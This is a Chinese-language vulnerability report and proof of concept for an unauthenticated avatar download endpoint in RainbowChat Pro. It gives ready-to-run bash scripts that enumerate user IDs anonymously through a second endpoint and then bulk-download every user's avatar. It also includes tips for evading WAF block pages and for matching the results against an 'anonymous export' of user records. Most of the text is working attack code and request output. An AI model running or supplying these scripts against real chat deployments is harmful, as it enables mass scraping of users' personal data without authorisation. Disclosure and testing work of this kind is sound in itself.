# RainbowChat /rainbowchat-pro/UserAvatarDownloader —— 零鉴权按 user_uid 下载任意用户头像

## 端点
GET https://<IM_HOST>/rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=<uid>

## 实测请求（无 Cookie / 无 Token / 无 Authorization）
GET /rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=400215 HTTP/2
Host: <IM_HOST>
User-Agent: <UA>

## 实测响应
HTTP/2 200
content-disposition: inline;filename="400215_<md5>.jpg"
content-type: image/jpeg
content-length: 75532
# binary head: ff d8 ff e0 00 10 4a 46 49 46  ->  JFIF, JPEG 640x640
# sha256: 6adf0b99a9ebaba48902341fcfe7e543a5757c54984d03c71f4dee1bca16793b  (重放逐字节一致)

## 阴性对照
GET ...?action=ad&user_uid=406882        -> 200, content-length: 0, 空 body
GET ...?action=ad&user_uid=999999999     -> 200, content-length: 0, 空 body
GET ...?action=ad                        -> 200, content-length: 0, 空 body
# 结论：无头像/无用户统一空响应，不泄露存在性；阳性返回的图确实绑定被请求 uid

## 复现脚本（可直接跑）
```bash
#!/usr/bin/env bash
# usage: bash poc.sh https://<IM_HOST> 400215 [more uid...]
set -u
BASE="${1:?base url, e.g. https://im.example.com}"; shift
for uid in "$@"; do
  out="avatar_${uid}.bin"
  echo "== uid=$uid"
  curl -sS --noproxy '*' -D "hdr_${uid}.txt" -o "$out" \
       "$BASE/rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=${uid}"
  # 判据：200 + image/jpeg + 长度>0 + JPEG magic
  head -c 4 "$out" | xxd -p
  grep -iE '^(HTTP/|content-type|content-length|content-disposition)' "hdr_${uid}.txt"
  [ -s "$out" ] && sha256sum "$out"
  sleep 0.5
done
```

## 批量收割（先解决 uid 来源）
```bash
# 1) 从同站匿名枚举取 uid（rest_post 分发协议，零凭证）
curl -sS --noproxy '*' -X POST "$BASE/rainbowchat-pro/rest_post" \
  -H 'Content-Type: application/json' \
  --data-binary '{"processorId":1008,"jobDispatchId":3,"actionId":23,"newData":"{\"local_uid\":\"1\",\"sex_condition\":\"\"}","oldData":""}' \
  | python3 -c 'import sys,json,re; print("\n".join(sorted(set(re.findall(r"\"user_uid\":\s*\"?(\d+)", sys.stdin.read())))))' > uids.txt

# 2) 逐 uid 取头像（限速，落盘时以 uid 命名便于对账）
while read u; do
  curl -sS --noproxy '*' -o "av_$u.jpg" -D "hd_$u.txt" \
    "$BASE/rainbowchat-pro/UserAvatarDownloader?action=ad&user_uid=$u"
  sleep 0.6
done < uids.txt
ls -l av_*.jpg | awk '$5>0' | wc -l   # 有头像的条数
```

## 判据（缺一不下结论）
1. HTTP 200 且 content-type: image/jpeg
2. content-length > 0 且 body 以 ff d8 ff e0 开头（真 JPEG）
3. content-disposition 文件名以 `<user_uid>_` 开头（证明绑定该 uid）
4. 同 uid 重放 sha256 一致（排除缓存/偶发）
5. 不存在的 uid / 缺参 → 200 + 空 body（阴性对照成立）

## 对账用法（把"导出数据是真的"钉死）
匿名导出记录（如 im_export.jsonl）中某 uid 的 `userAvatarFileName`
与响应头 `content-disposition` 里的文件名逐字一致 ⇒ 导出值对应真实前端媒体，
可作为「导出值 ↔ 前端展示物」的实体对账证据。

## 常见失败原因
- 200 + content-length:0：该 uid 无头像或不存在（接口对两者统一空响应，不可当存在性 oracle）
- 返回 HTML / 非 JPEG：走了本地代理或撞上 WAF 拦截页 → 加 --noproxy '*'、换洁净 UA
- 401/403：该部署在 /rainbowchat-pro/ 前加了网关鉴权，或前缀/参数名不同，先回到前端 JS 确认
- 本接口不能枚举 uid：批量前先拿到 uid 列表（同站 rest_post actionId=7/23 匿名枚举）